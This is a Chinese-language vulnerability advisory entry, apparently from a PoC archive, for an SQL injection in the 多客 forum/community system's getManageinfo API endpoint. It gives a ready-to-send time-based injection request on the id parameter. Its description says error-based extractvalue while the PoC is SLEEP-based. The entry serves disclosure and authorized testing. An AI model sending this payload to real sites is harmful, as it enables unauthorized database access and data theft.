---
title: 多客圈子论坛系统 /api/index/quanManageList/getManageinfo SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 多客圈子论坛系统
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/BL3uv4OmvKvPoaJKB7iGdQCg53q0XscXGeo2KX5vURcXrkAAOjEoIllx6J-VwteBbHxLunAdGBocmmpyOWBrCytkbLlj3pZmVt4bpzEyzWkjpUSzQGR8BDjvHTwSOTif1Ae-31526Bpb
references:
- https://ddpoc.com/DVB-2025-10197.html
- https://cn-sec.com/archives/tag/getmanageinfo
- https://www.gm7.org/archives/3884
- https://zone.ci/secarticles/wx/483432.html
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/15
- https://cn-sec.com/archives/4455901.html
- https://www.gm7.org/archives/27275
---

# 多客圈子论坛系统 /api/index/quanManageList/getManageinfo SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BL3uv4OmvKvPoaJKB7iGdQCg53q0XscXGeo2KX5vURcXrkAAOjEoIllx6J-VwteBbHxLunAdGBocmmpyOWBrCytkbLlj3pZmVt4bpzEyzWkjpUSzQGR8BDjvHTwSOTif1Ae-31526Bpb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：多客圈子论坛系统
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

多客是一款基于PHP开发的社区电商管理系统，提供商品管理、订单管理、会员管理、营销活动、分销管理等核心功能，支持多商户入驻、一键铺货、直播带货等业务模式，广泛应用于社区团购、生鲜电商、本地生活服务等场景。多客系统的 /api/index/quanManageList/getManageinfo 接口存在SQL注入漏洞，攻击者可通过id参数构造恶意的SQL语句，利用extractvalue函数进行基于错误的SQL注入，获取数据库敏感信息。

## PoC

```http
GET /api/index/quanManageList/getManageinfo?id=1%29+AND+%28SELECT+8888+FROM+%28SELECT%28SLEEP%288%29%29%29qBqH%29+AND+%288888%3D888 HTTP/1.1
```

独立文件：[`pocs/2026/2026_多客圈子论坛系统-api-index-quanmanagelist-getmanageinfo-sql-注入漏洞.http`](../../pocs/2026/2026_多客圈子论坛系统-api-index-quanmanagelist-getmanageinfo-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://ddpoc.com/DVB-2025-10197.html
- https://cn-sec.com/archives/tag/getmanageinfo
- https://www.gm7.org/archives/3884
- https://zone.ci/secarticles/wx/483432.html
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/15
- https://cn-sec.com/archives/4455901.html
- https://www.gm7.org/archives/27275
